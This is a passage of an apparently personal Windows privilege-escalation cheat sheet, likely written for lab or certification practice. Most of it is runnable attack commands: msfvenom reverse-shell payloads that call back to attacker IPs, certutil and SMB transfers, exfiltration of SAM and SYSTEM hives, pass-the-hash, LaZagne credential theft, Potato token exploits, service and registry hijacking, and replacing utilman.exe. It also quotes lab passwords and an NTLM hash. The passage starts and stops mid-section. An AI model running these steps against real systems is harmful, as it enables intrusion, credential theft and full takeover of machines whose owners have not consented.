```
sc.exe qc <SERVICE NAME>
```

Check if it is stopped or running
```
sc.exe query <SERVICE NAME>
```
if stopped :
```
sc.exe start <SERVICE NAME>
```

-------

OR 

YOU CAN RUN : 

```
accesschk64.exe /accepteula -uwqvc <SERVICE NAME>
```
And if it gives RW Everyone

continue the steps above 
from 
```
now transfer netcat to this location : `C:\windows\tasks\nc.exe`
then : 
```


#### ==🔵Winpeas (Look for easy wins here first)==

##### ==🔴Setup : ==
###### If nothing works , then try Winpeas
Download `winPEASx64.exe` : 
```
https://github.com/peass-ng/PEASS-ng/releases/tag/20260922-7b7c14db
```
transfer to windows
```
python3 -m http.server 8000
```

```
certutil -f -urlcache http://192.168.49.124:8000/winPEASx64.exe "winPEASx64.exe"
OR 
wget 10.10.14.63/winPEASx64.exe -o winPEASx64.exe
```
it will take up some time to receive

run : 
```
.\winPEASx64.exe > windows.txt
```
If error in shell :
Check whether winPEAS is still running
```
tasklist | findstr /i winpeas
```
keep it running if the file size in increasing

transfer back to kali : 
On Kali start SMB server : 
```
impacket-smbserver share . 
# if error - wants smb2 : 
impacket-smbserver share . -smb2support
```
On windows transfer files : 
```
copy <input file name> \\<kali ip>\share\<output file name>
# ex. copy windows.txt \\192.168.131.128\share\windows.txt
```

##### ==🔴Search the output : ==

For searching a specific thing in winpeas : 
```
grep -aiA 10 "Looking if you can modify any service registry" windows.txt
grep -aiA 10 "AlwaysInstallElevated" windows.txt
grep -aiA 10 "startup" windows.txt
grep -aiA 10 "putty" windows.txt
```

if found creds in putty , login using ssh

==🔴Look for :==
1. Looking for AutoLogon credentials

### ==🟢Service Abuse : ==

###### Windows Service Enumeration : 

Displays services and their current states, such as `RUNNING` or `STOPPED`.
```
sc query
```

Lists Windows services, the accounts running them, and their executable paths :
```
wmic service get name, startname, pathname
```
From here look for those services :
1. don't focus on system32 or admin directories
2. which are in "program files" or "tmp" or "users" directory  or custom directories
3. Look for "LocalSystem"
4. which seems like custom services not default ones
5. which you can modify 
6. Which don't have quoted path (" ")

to get more details about a specific service which you find interesting: 
```
sc qc <service name>
```
see start type , binary path and service start name
we need to check if the binary path is writeable/modifiable
###### ==🔵Automated Tools : ==

SharpUp :
downlaod from : 
https://github.com/r3motecontrol/Ghostpack-CompiledBinaries/blob/master/SharpUp.exe
transfer to windows 
switch to cmd
```
cmd
```
Run SharpUp
```
.\SharpUp.exe audit
```

accesschk : 
Download from :
https://learn.microsoft.com/en-us/sysinternals/downloads/accesschk
unzip 
transfer `accesschk.exe` to windows 
run :
```
.\accesschk.exe -cv <servicename> -accepteula
```

PowerUp (PowerShell) :
download from :
https://github.com/PowerShellEmpire/PowerTools/blob/master/PowerUp/PowerUp.ps1
transfer to windows 
switch to power shell : 
```
powershell
```
Import PowerUp in powershell
```
Import-Module .\PowerUp.ps1
```
Run all checks
```
Invoke-AllChecks
```

----

start python server : 
```
python3 -m http.server 8000
```
download on windows :
```
powershell iwr http://192.168.163.199:8000/accesschk.exe -o accesschk.exe
```

###### ==🔵Method 1 : Change the Service Executable in the path (Modifiable Service Files/Binaries)==

Use SharpUp and Look for
=== Modifiable Service Binaries ===

```cmd
wmic service get name, startname, pathname
```
can be quoted path as well here

```
sc qc filepermsvc
```
Look for START_TYPE ,  BINARY_PATH , SERVICE_START_NAME(should be Localsystem)

```
icacls "C:\Program Files\File Permissions Service\filepermservice.exe"
```
we only look for  W (Write-only access)* , M (Modify access), F (Full access) for our group
so it means we can edit this path 

and well replace the service.exe with our reverse shell
go to > https://www.revshells.com/ > msfvenom > Windows Stageless Reverse TCP (x64)
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<kali IP> LPORT=4444 -f exe -o reverse.exe
```
enter our kali ip and port
start listener on kali 
```
rlwrap -cAr nc -lvnp 4444
```
transfer to windows on the same `service.exe` file location
start python server : 
```
python3 -m http.server 8000
```
download on windows directly to path :
```
certutil -f -urlcache http://192.168.163.199:8000/reverse.exe "C:\Program Files\File Permissions Service\filepermservice.exe"
```
or 
download normally then replace the service .exe file
```
copy reverse.exe
```

check the current state and if we start start/stop service or it's autostart
```
sc.exe qc <binary name>
sc.exe query <binary name>
```

---

If its `START_TYPE : AUTO_START` :
start listener on kali : 
```
rlwrap -cAr nc -lvnp 4444
```
restart pc :
```
shutdown /r
```
**scheduled shutdown** (wait for some time)
you will get rev shell back

----

If its "demand_start" it wont start automatically 
Restart the service (or wait for reboot if no permissions)
```
net start <service_name>
net stop <service_name>
# sc start
# sc stop
```
well get a reverse shell back 

---

If you get error when replacing the binary :
```
The process cannot access the file because it is being used by another process.
```
Then move the original binary to some other location first or just rename it in the same folder : 
```
move C:\bd\bd.exe C:\bd\bd_backup.exe (orignal -> new path)
```
then move our reverse shell to the original path :
```
move reverse.exe C:\bd\bd.exe
```

###### ==🔵Method 2 : Change the Service Executable path==

Use SharpUp and Look for
=== Modifiable Services ===

```
sc qc daclsvc
```
Look for START_TYPE ,  BINARY_PATH , SERVICE_START_NAME(should be Localsystem)

```
icacls "C:\Program Files\DACL Service\daclservice.exe"
```
we only look for  W (Write-only access)* , M (Modify access), F (Full access) for our group
so it means we can edit this path 

we see we have neither of W , M , F in this 
that means we cannot write or modify this 
now well check if we can modify its path

well use accesschk : 
follow steps from there now
look for `RW Everyone : SERVICE_CHANGE_CONFIG`
this permission should be in everyone or you group in which you are in 
that means we can modify the file path 

and well replace the service.exe with our reverse shell
go to > https://www.revshells.com/ > msfvenom > Windows Stageless Reverse TCP (x64)
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<kali IP> LPORT=4444 -f exe -o reverse.exe
```
enter our kali ip and port
start listener on kali 
```
rlwrap -cAr nc -lvnp 4444
```
transfer to windows on the same `service.exe` file location
start python server on kali : 
```
python3 -m http.server 8000
```
switch to :temp folder on windows :
```
cd C:\temp
```
download on windows :
```
certutil -f -urlcache http://192.168.163.199:8000/reverse.exe reverse.exe
```
change bin path 
```
sc config daclsvc binpath= "C:\temp\reverse.exe"
```
verify it again 
```
sc qc daclsvc
```
now start listener and start the service
```
net start daclsvc
```
well get the shell back

###### ==🔵Method 3 : Unquoted Service Paths==

Lists Windows services, the accounts running them, and their executable paths :
```
wmic service get name, startname, pathname
```
From here look for those services :
1. Which don't have quotes (" ")
2. **Contains whitespaces** (e.g., `C:\Program Files\Some Folder\app.exe`)
3. which seems like custom services not default ones
4. don't focus on system32 or admin directories
5. which are in program files or tmp or users directory 
6. Running as **LocalSystem**
No quotes + spaces in path + LocalSystem = **exploitable**

automated way : (do manual also)
well use PowerUp (PowerShell) for that
go to automated tools for that
You can also use the targeted function:
```powershell
Get-ServiceUnquoted
```
now look for `[*] Checking for unquoted service paths...`

now for ex. if we get `C:\Program Files\Unquoted Path Service\Common Files\unquotedpathservice.exe`
we have to check recursively from the starting of folder path till ending to see if we have write access to the folder or not
till we get we only look for  W (Write-only access)* , M (Modify access), F (Full access) for our group
so it means we can edit this folder contents ex. "BUILTIN\Users:(F)"
```
icacls C:\
icacls "C:\Program Files"
icacls "C:\Program Files\Unquoted Path Service"
icacls "C:\Program Files\Unquoted Path Service\Common Files"
```
after the get the folder where we have writeable permissions for : 
ex. so in this the search order will be for system as 
```
C:\Program.exe
C:\Program Files\Unquoted.exe
C:\Program Files\Unquoted Path.exe
C:\Program Files\Unquoted Path Service\Common.exe
C:\Program Files\Unquoted Path Service\Common Files\unquotedpathservice.exe 
```
make a reverse shell with the name of "FOLDER NAME FIRST WORD.exe"
transfer to windows 
and paste in this path

go to > https://www.revshells.com/ > msfvenom > Windows Stageless Reverse TCP (x64)
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.163.199 LPORT=4444 -f exe -o Common.exe
```
enter our kali ip and port
start listener on kali 
```
rlwrap -cAr nc -lvnp 4444
```
transfer to windows on the same `service.exe` file location
start python server on kali : 
```
python3 -m http.server 8000
```
download on windows :
If you want to download directly to a path :
```
certutil -f -urlcache http://192.168.163.199:8000/Common.exe "C:\Program Files\Unquoted Path Service\Common.exe"
```
start the service
```
net start unquotedsvc
```
well get the shell back
###### ==🔵Method 4 : DLL Hijacking ==

SAME AS UNQUOTED SERVICE PATHS CONCEPT

PowerUp (PowerShell) :
download from :
https://github.com/PowerShellEmpire/PowerTools/blob/master/PowerUp/PowerUp.ps1
transfer to windows 
switch to power shell : 
```
powershell
```
Import PowerUp in powershell
```
Import-Module .\PowerUp.ps1
```
Run all checks
```
Invoke-AllChecks
```
Look for `Checking %PATH%" for potentially hijackable DLL locations`

Enumeration 1 : 
ProcMon :
```
▹ Add Filter: Process Name = yourapp.exe (process name , is , <filename>.exe , include , add , apply)
▹ Add Filter: Result = NAME NOT FOUND
```

and serach for `dllsvc` 
```
sc qc dllsvc
```
now we start the service manually again : 
```
sc start dllsvc
```
observe on procmon 
we see some entries it is creating some files 
we see how much access we have on this folder which it is using
```
icacls "C:\Program Files\DLL Hijack Service"
```
again well check other folder , check all 
acc to the path
```
echo %PATH%
```
now well make a malicious dll using msfvenom 
make the output file of the same name 
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.163.199 LPORT=4444 -f dll -o hijackme.dll
```
now well transfer to windows now 
start python server on kali : 
```
python3 -m http.server 8000
```
download on windows :
If you want to download directly to a path :
```
certutil -f -urlcache http://192.168.163.199:8000/hijackme.dll "C:\temp\hijackme.dll"
```
start listener on kali 
```
rlwrap -cAr nc -lvnp 4444
```
stop service 
```
sc stop dllsvc
```
then start 
```
sc start dllsvc
```
we get a reverse shell back : 

OPTION 2 : 

Enumeration 2 :
Check permissions to unprivileged paths
```
▹ icacls <directory>
▹ accesschk.exe -accepteula -dqv <directory>
```

Exploit :
Create a payload 
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<kali ip> LPORT=4444 -f dll -o hijackme.dll
```
Place the DLL in the writable path
```
copy reverse.dll <writable_dll_path>
```
Restart the service (or wait for reboot if no permissions)
```
sc start <service_name>
sc stop <service_name>
```

### ==🟢Sensitive Credentials==

###### ==🔵Unattended Windows Installations==

first come to C:\ folder 
```
cd C:\
```
search all files in C:\
```
dir /s /b | findstr /i "unattend.xml"
```
then view each file by 
```
type "full path of file"
```
###### ==🔵Powershell History==

switch to PowerShell : 
```
PowerShell
```

**Check the PowerShell history location**
Run this inside your Evil-WinRM session:
```
(Get-PSReadlineOption).HistorySavePath
```
This command tells you where the current user's command history is stored.

**Try the expected history file**
```
type C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ServerRemoteHost_history.txt
```
Your output:
```
Cannot find path ... because it does not exist.
```
This means that particular file was not present. It does not mean PowerShell history was unavailable.

Navigate to the PSReadLine directory
```
cd C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine
```
Check its contents:
```
dir
```
the relevant file was named `ConsoleHost_history.txt`, not `ServerRemoteHost_history.txt`.

Read the command history
```
type ConsoleHost_history.txt
```
Or:
```
Get-Content ConsoleHost_history.txt
```
recorded output:
```
C:\users\support\admintool.exe hghgib6vHT3bVWf cmd
C:\users\support\admintool.exe cmd

shutdown /r /t 7
```
This is the important discovery.
The first command shows that someone previously executed:
```
C:\users\support\admintool.exe hghgib6vHT3bVWf cmd
```
The value `hghgib6vHT3bVWf` was supplied as an argument to AdminTool.

Check the backup history file
```
type ConsoleHost_history.txt.1
```
Output:
```
C:\users\support\admintool.exe hghgib6vHT3bVWf cmd
C:\users\support\admintool.exe cmd
```
This confirmed that the same command appeared in another saved history file.

Use the discovered credential on MS02
From your Kali terminal, you then tried the discovered value against MS02:
```
evil-winrm -i 10.10.143.154 -u Administrator -p 'hghgib6vHT3bVWf'
```
Verify the account:
```
whoami
```
You obtained Administrator access to MS02.

----

LOOK FOR `PSCredential ('svc_deploy', $p)` THE FIRST ONE IN BRACKETS WILL BE THE USERNAME
```
cat C:\Users\legacyy\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

run : 
```
Get-ChildItem C:\ -Recurse -File -Force -ErrorAction SilentlyContinue |
    Where-Object {
        $_.FullName -match 'transcript|history|ConsoleHost_history'
    } |
    Select-String -Pattern 'password|passwd|pwd|credential|net use|ConvertTo-SecureString|PSCredential' `
        -CaseSensitive:$false -ErrorAction SilentlyContinue
```
IN THE `-Pattern` you can also add the usersnames you find by going to the `cd C:\Users\` foler

CMD : 
```
type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
```

PowerShell : 
```
cat (Get-PSReadlineOption).HistorySavePath
```

This powershell oneliner aims to find hidden files that may contain credentials of any users on the host. It’ll take some minutes to complete, so you can do this after PowerUp and Winpeas. It can find credentials those scripts doesn’t always pick up, so it’s worthwhile to check. Simply append the users you’d like to check for at the end of the script. This is important so you hopefully catch credentials that’s related to that user. The script also checks hidden files. Example of how it may look like if you just look for these 3 users. I recommend checking for all domain users, or at least all non-default users on the host:
```
Get-ChildItem -Path C:\\ -Recurse -Force -Include *.config,*.ini,*.xml,*.bak,*.txt,*.ps1,*.log,*.json,*.yml,*.yaml,*.env,*.cs,*.vb,*.vbs,*.key,*.pem,*.crt,*.rdp,*.kdbx -File -ErrorAction SilentlyContinue | Where-Object { $_.FullName -notmatch 'C:\\Windows' } | Select-String -Pattern "pwd=", "password=", "username=", "user=", "pass=", "ryan", "abigail", "melanie"
```

If you get too much output you can easily exclude specific directories or extensions you don’t want as part of the output like so:
```
Get-ChildItem -Path C:\\ -Recurse -Force -Include *.xml,*.bak,*.txt,*.ps1,*.log,*.env,*.cs,*.vb,*.vbs,*.key,*.pem,*.crt,*.rdp,*.kdbx -File -ErrorAction SilentlyContinue | Where-Object { $_.FullName -notmatch 'C:\\Windows|C:\\Program Files\\|C:\\Programdata\\' } | Select-String -Pattern "pwd=", "password=", "username=", "user=", "pass=", "ryan", "abigail", "melanie"
```

If you’re running with cmd you can also wrap the command inside powershell -C like so:
```
powershell.exe -c "Get-ChildItem -Path C:\\ -Recurse -Force -Include *.config,*.ini,*.xml,*.bak,*.txt,*.ps1,*.log,*.json,*.yml,*.yaml,*.env,*.cs,*.vb,*.vbs,*.key,*.pem,*.crt,*.rdp,*.kdbx -File -ErrorAction SilentlyContinue | Where-Object { $_.FullName -notmatch 'C:\\Windows\\' } | Select-String -Pattern 'pwd=', 'password=', 'username=', 'user=', 'pass=', 'ryan', 'abigail', 'melanie'"
```
It recursively checks the content of all files of the filesystem and excludes the paths you specify with -notmatch, so give it some time to run.
###### ==🔵Saved Windows Credentials==

```shell-session
cmdkey /list
```
do to see which all groups have which all users
```
net user
```
While you can't see the actual passwords, if you notice any credentials worth trying, you can use them with the `runas` command and the `/savecred` option
```shell-session
runas /savecred /user:<found username here> cmd.exe
runas /savecred /user:admin cmd.exe
```
###### ==🔵IIS Configuration==

```shell-session
type C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config | findstr connectionString
```
find 
```
<add connectionString
```
in last 
###### ==🔵Retrieve Credentials from Software: PuTTY==

To retrieve the stored proxy credentials, you can search under the following registry key for ProxyPassword with the following command:

```shell-session
reg query HKEY_CURRENT_USER\Software\SimonTatham\PuTTY\Sessions\ /f "Proxy" /s
```

**Note:** Simon Tatham is the creator of PuTTY (and his name is part of the path), not the username for which we are retrieving the password. The stored proxy username should also be visible after running the command above.

It might be that the user same password for system as well so try it also
###### ==🔵Browser saved passwords : ==

download `Lazagne.exe `from : 
```
https://github.com/AlessandroZ/LaZagne/releases/tag/v2.4.7
```
transfer to windows 
```
.\LaZagne.exe all
.\laZagne.exe browsers
.\laZagne.exe browsers -firefox
```
###### ==🔵Passwords - Security Account Manager (SAM)==

The standard locations are:
```
C:\Windows\System32\config\SAM
C:\Windows\System32\config\SYSTEM
```

If for ex. system has insecurely stored backups of the SAM and SYSTEM files in the C:\Windows\Repair\ directory

we go to the directory
```
cd C:\Windows\Repair
C:\Windows\Repair>dir
```
Transfer the SAM and SYSTEM files to your Kali VM using SMB 
On Kali start SMB server : 
```
impacket-smbserver share .
```
On windows transfer files : 
```
copy <input file name> \\<kali ip>\share\<output file name>

# copy SAM \\192.168.163.199\share\SAM
# copy SYSTEM \\192.168.163.199\share\SYSTEM
```
now well use secrets dump by impacket 
```
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

==🔵Method 1 : Pass the Hash (Preferred)==
now well do pass the hash using psexec to gain admin 
since we got admin hash
**Hash format:** `uid:rid:lmhash:nthash` — the **last hash** (after the second `:`) is the **NTLM hash** you want.
```
impacket-psexec Administrator@<windows target ip> -hashes :<password hash>
```
 Spacing is strict. The format is `-hashes :<NTLM_HASH>` (colon before the hash, no LM hash).
for some user it might work for some users it might now
```
impacket-psexec admin@10.49.149.124 -hashes :a9fdfa038c4b75ebc76dc855dd74f0da
```
well get a shell of admin

==🔵Method 2 : Password cracking ==
john will automatically identify the hashing algorithm
```
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt --format=nt
```
You can use the cracked password to log in as the admin using winexe or RDP.
### ==🟢Registry Attacks==

Windows Registry = A shared database where Windows stores configuration settings.
###### ==🔵Autorun==

Enumeration : 
Check Run or RunOnce keys :
```
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce
```

Check write access to the exe for current user:
check for both the paths locations 
```
icacls <directory/file>
accesschk.exe -accepteula -wuqv [file]
```
we only look for  W (Write-only access)* , M (Modify access), F (Full access) for our group
so it means we can edit this path 

paste reverse shell (.exe) to that location to replace the program that is starting in Autorun
Start a listener on Kali

Wait for the administrator to log on
restart the Windows VM.
Open up a new RDP session (with username as admin) to trigger a reverse shell running with admin privileges.

###### ==🔵Weak Registry Permissions (changing path of executable in registry)==

OR use `PrivescCheck` :
Severity : High

TA0004
Name : Services : Registry permissions 

Modifiable path : `<has a registry path>`

---------

Use Winpeas 
grep only that section from winpeas output 
```
grep -aiA 5 "Looking if you can modify any service registry" windows.txt
```

now we get details about this service in registry for full `ImagePath`
```
reg query HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\regsvc
```

we check for our permissions on the path :
switch to PowerShell
```
Get-Acl -Path "HKLM\System\CurrentControlSet\services\regsvc" | fl
```
Look for `Access : NT AUTHORITY\INTERACTIVE Allow  FullControl`

now we make a reverse shell 
switch to :temp folder on windows :
```
cd C:\temp
```
download on windows :
```
certutil -f -urlcache http://192.168.163.199:8000/reverse.exe reverse.exe
```

now we modify the original registry path so that the service loads our reverse shell
```
reg add HKLM\System\CurrentControlSet\services\regsvc /v ImagePath /d "C:\temp\reverse.exe" /f
```

now we check if we start this service ourself or not 
```
sc qc regsvc
```
also check `BINARY_PATH_NAME` here to see if path changed or not
if it says `START_TYPE : DEMAND_START` , we can start it manually
or if it says `START_TYPE : AUTO_START` and we have SeShutdown privilege , we can restart the machine and get shell

start listener on kali 
```
rlwrap -cAr nc -lvnp 4444
```

we start the service now 
```
sc start regsvc
```
we get a shell back 

###### ==🔵AlwaysInstallElevated==

Enumerate : 
```
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer

reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer
```
For BOTH Registry keys : 
`AlwaysInstallElevated` must be set to `1` (`0x1`) 
`DisableMSI`  should be set  to `0` (`0x0`)  i.e False so we can execute our `.msi`

now well make a reverse shell of `.msi`
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.163.199 LPORT=4444 -f msi > reverse.msi
```
enter our kali ip and port
start python server on kali : 
```
python3 -m http.server 8000
```
download on windows :
```
certutil -f -urlcache http://192.168.163.199:8000/reverse.msi reverse.msi
```
start listener on kali 
```
rlwrap -cAr nc -lvnp 4444
```
run the msi
```
.\reverse.msi
#if 1st one doesnt work , use : 
# msiexec /quiet /qn /i reverse.msi
```
well get a reverse shell back 
### ==🟢Privilege Attacks==

#### ==🔵to check current privileges==
```
whoami /priv
whoami /all
```
`State` of the Privilege should be `Enabled`

==🔴check `systeminfo` to know architecture first 32 bit or 64 bit==
```
systeminfo
```
#### ==🔵if SeImpersonatePrivilege : Disabled : ==
Full powers : 
```
https://github.com/itm4n/FullPowers
```
download : `FullPowers.exe`
run : 
```
.\FullPowers.exe
```

#### ==🔵SeImpersonate/SeAssignPrimaryToken Privilege==

###### ==🔵GodPotato : ==
```
https://github.com/BeichenDream/GodPotato
```
download the net4 version (try all versions if one does not work)
upload a reverse shell also to same folder as God Potato
Then from the Windows LOCAL SERVICE shell:
```
.\GodPotato-NET4.exe -cmd reverse.exe
```
start listener 
well get rev shell back
###### ==🔵PrintSpoofer (Windows 10/Server 2016 1607, Server 2019)==

Windows 10/Server 2016 1607, Server 2019

download from 
```
https://github.com/itm4n/PrintSpoofer/releases/tag/v1.0
```
download PrintSpoofer32.exe or PrintSpoofer64.exe
```
systeminfo
```
If error : try for both print spoofer 32 bit and 64 bit according to your need
transfer to windows
start python server
```bash
python3 -m http.server 8000
```
on windows , get file from kali : 
```cmd
powershell iwr http://192.168.163.199:8000/PrintSpoofer64.exe -o PrintSpoofer64.exe
```
on windows , get reverse shell also from kali : 
```cmd
powershell iwr http://192.168.163.199:8000/reverse.exe -o reverse.exe
```
start listener on kali : 
```bash
rlwrap -f . nc -lvnp 4444
```
run print spoofer 
```
PrintSpoofer64.exe -c reverse.exe -i
```
we get rev shell back 
if we didn't wanted a call back to our listener using a reverse shell
we could have gotten system in same shell as well
```
PrintSpoofer64.exe -c "C:\Windows\System32\cmd.exe" -i
```
###### ==🔵Juicy Potato (Windows 7/8/10 ; Server 2008/2012/2016) : ==

Windows 7, Windows 10/Server 2016 1803
If its Windows 7 / Server 2008 R2 - x86 / 32-bit

search on google for - "juicy potato 32 bit github"
download : `Juicy.Potato.x86.exe` , rename if necessary
```
https://github.com/ivanitlearning/Juicy-Potato-x86/releases

https://github.com/ohpe/juicy-potato/releases
# x64 version
```

transfer to windows : 
```
python3 -m http.server 8000
```
Windows get file : 
```
certutil -f -urlcache http://10.10.14.138:8000/JuicyPotato.exe JuicyPotato.exe
```

now we make a reverse shell 
For 32 bit x86 architecture : 
```
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.138 LPORT=4444 -f exe -o reverse.exe
```
start listener on kali 
```
rlwrap -cAr nc -lvnp 4444
```
start python server on kali : 
```
python3 -m http.server 8000
```
transfer to windows
```
certutil -f -urlcache http://10.10.14.138:8000/reverse.exe reverse.exe
```

now run the juicy potato 
REMEBER TO CHANGE THE "CLSID" AS PER VERSION OF WINDOWS
```
.\JuicyPotato.exe -t * -p "C:\Users\Public\reverse.exe" -l 4444 -c {6d18ad12-bde3-4393-b311-099c346e6df9}
```
we get reverse shell back 
if the exploit is not working , change CLSID as per version of windows for the exploit to work 
```
https://github.com/ohpe/juicy-potato/tree/master/CLSID
# https://github.com/ohpe/juicy-potato/tree/master (CLSID folder)
#see last column it should be nt authority\system
```
###### ==🔵RoguePotato : ==
Windows Server 2019 1809 -
download `RoguePotato.zip` from 
```
https://github.com/antonioCoco/RoguePotato
https://github.com/antonioCoco/RoguePotato/releases/tag/1.0
```
we not transfer it to windows 
start python server
```bash
python3 -m http.server 8000
```
on windows , get file from kali : 
```cmd
powershell iwr http://192.168.163.199:8000/RoguePotato.exe -o RoguePotato.exe
```
Set up a socat redirector on Kali, forwarding Kali port 135 to port 9999 on Windows:
```
sudo socat tcp-listen:135,reuseaddr,fork tcp:<victim windows IP>:9999
```
run it it wont give any output
now well transfer a reverse shell also to same folder of rogue potato 
star listener on kali
```
rlwrap -f . nc -lvnp 4444
```
on windows run rogue potato 
```
RoguePotato.exe -r <kali ip> -e reverse.exe -l 9999
```
we get a rev shell back 

#### ==🔵SeTakeOwnership==

we take ownership of utilman
```
takeown /f C:\Windows\System32\utilman.exe
```
confirm check who is the owner : 
```
powershell (Get-Acl "C:\windows\system32\utilman.exe").Owner
```
now give access of utilman to our user
```
icacls C:\Windows\System32\Utilman.exe /grant <username>:F
```
we saw from owner command , our username , so 
```
icacls C:\Windows\System32\Utilman.exe /grant THMTakeOwnership:F
```

now we make a reverse shell and transfer it to windows 
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<kali IP> LPORT=4444 -f exe -o reverse.exe
```
start python server on kali : 
```
python3 -m http.server 8000
```
start listener on kali 
```
rlwrap -cAr nc -lvnp 4444
```
if you want in current directory : 
```
certutil -f -urlcache http://192.168.163.199:8000/reverse.exe reverse.exe
```

now well replace our reverse shell with the utilman 
```
copy reverse.exe C:\windows\system32\utilman.exe
```
overwrite : yes

now we trigger utilman
from start windows menu > user round icon > lock 
now click on ease of access button 
after clicking we will get reverse shell back
#### ==🔵SeBackup/SeRestore Privilege==

we take out SAM and SYSTEM from registry directly
and then well save it locally in our documents
```
reg save hklm\sam sam
reg save hklm\system system
```
now well transfer these back to our kali 

On Kali start SMB server : 
```
impacket-smbserver share . -smb2support
```
On windows transfer files : 
```
copy sam \\10.10.14.138\share\sam
copy system \\10.10.14.138\share\system

# ex. copy windows.txt \\192.168.131.128\share\windows.txt
```

now we dump these files
```
impacket-secretsdump -sam sam -system system LOCAL
```
we get admin hash
```
Format: RID : LM hash : NT hash
```

#### ==🔵SeDebugPrivilege : ==

Go to 
```
https://github.com/bruno-1337/SeDebugPrivilege-Exploit/releases
```
download :
```
SeDebugPrivesc.exe
```

transfer to windows victim

Go to https://www.revshells.com/
Use Reverse > windows > PowerShell #3 (Base64)
enter kali ip and port
copy the payload

start listener on kali 


Now in the victim shell : 
search all the processes : 
If in cmd : 
```
powershell -c 'ps'
```
If in powershell : 
```
ps
```
see only the last column `ProcessName` and the 3rd last column `Id` for the process ID 

If it gives error `Failed to open process` then try another process id and its process name

Identify a suitable SYSTEM-owned process, such as `lsass` or `winlogon` or  `vmtoolssd` or `smss` or `conhost` process ID
or any other try one by one

Usage
```
.\SeDebugPrivesc.exe <PID> <Copied Reverse shell>
```
you will get a listener back 
you should get shell as `nt autority\system` if it's a different username , try with another process ID

now again add user to admin and dump hashes
you can check in your previous shell by `whoami` to see which user to add to admins


### ==🟢Other Windows Components==

#### ==🔵local accounts==

Once you login to any user on any machine 
check for local accounts also present on that machine : 
Remember that local accounts and domain accounts are different authentication identities.

This displays local accounts :
```
net user
```
This displays domain accounts :
```
net user /domain
```

Test local authentication
On Kali , test the known local password::
```
netexec smb ips -u <local username> -p <passwrds> --local-auth
```
CLIENT-1 returns `Pwn3d`.
This confirms `<local username>` is a local administrator on CLIENT-1.
#### ==🔵Putty==

Found PUTTY has installed at `C:\Program Files`

PUTTY stores user credentials in plain text in windows registry, and we got the user password
https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1552.002/T1552.002.md

In powershell , run : 
```
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /t REG_SZ /s
```

you will find password like : 
```
zachary:h3R@tC@tch3r
```

Connect with RDP as username, but still can't found proof.txt
until I run the powershell as administrator
so run powershell as administrator

#### ==🔵Kernel Exploitation ==

check `systeminfo`
```
systeminfo
wmic qfe get Caption,Description,HotFixID,InstalledOn
```
look for `OS Name` , `OS Version` , `Hotfix(s)` , `System Type`

Find matching exploits
```
▹ searchsploit windows kernel <build number> <OSversion>
▹ ExploitDB
▹ GitHub
```

now to compile there are 2 different ocmmanads
gcc - when code is in C 
g++ when code is in C++
if i want to compile for 64 bit :
```
x86_64-w64-mingw32-gcc exploit.c –o exploit.exe
```
if i want to compile for 32 bit :
```
i686-w64-mingw32-gcc exploit.c –o exploit.exe
```

----

Alternative with Metasploit : 

First establish a reverse shell in Metasploit : 
Both the reverse shell you are creating and the payload you are setting in multi handler should be same value
create reverse shell For Metasploit Meterpreter handler : 
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.138 LPORT=4444 -f exe -o reverse.exe
```
transfer to windows 
now back on kali start listener 
```
msfconsole -q
use multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set lhost 10.10.14.174 [Kali VM IP Address] 
set lport 4444
run
```
now run our reverse shell on windows : 
```
reverse.exe
```

Exploitation  : 
Kali VM : 
now we will background this shell session and use our payload 
```
background
use post/multi/recon/local_exploit_suggester
set session 1
show options
run
```

it has now identified a lot of potential cves for the kernel version : 
green ones are vulnerable , red ones are not
well use one of these now , preferably starting from the newest i.e from bottom green ones 
```
use exploit/windows/local/cve_2022_21999_spoolfool_privesc
set session 1 
show options
set lhost 10.10.14.174
set lport 5555                  #change the port now 
run
```
well open shell now 
```
meterpreter > shell
```


For windows 7 you can use : 
```
exploit/windows/local/ms16_014_wmi_recv_notif
```
For windows 10 you can use : 
```
exploit/windows/local/cve_2022_21999_spoolfool_privesc
exploit/windows/local/cve_2022_21882_win32k
exploit/windows/local/cve_2020_0796_smbghost
exploit/windows/local/cve_2020_1048_printerdemon 
```

#### ==🔵Windows patches==

On CLIENT-1:
```
systeminfo
```

Copy the output to the clipboard:
```
systeminfo | clip
```

On Kali:
```
git clone https://github.com/bitsadmin/wesng.git
cd wesng
```

Create the system-information file:
```
gedit systeminfo.txt
```

Paste the copied output.
Update the vulnerability database:
```
python3 wes.py --update-wes
```

Run the complete check:
```
python3 wes.py systeminfo.txt
```

Filter for critical vulnerabilities with public exploits:
```
python3 wes.py systeminfo.txt -e -s critical
```
The walkthrough says the filtered results do not provide an actionable exploit.

#### ==🔵Scheduled Tasks==

##### ==🔴Method 1 :==

use CMD:
Check all scheduled tasks : 
```
powershell -c "Get-ScheduledTask | where {$_.TaskPath -notlike '\Microsoft*'} | Format-Table TaskName,TaskPath,State"
```
If already in powershell : Remove the `powershell -c "` and the ending `"`
Note , Uncommon `TaskName` like `backupsvcweb` which is non default

Inspect `BackupSvcWeb`
```
schtasks /query /tn "backupsvcweb(this is task name)" /V /FO LIST
```
SEE THESE FIELDS : 
```
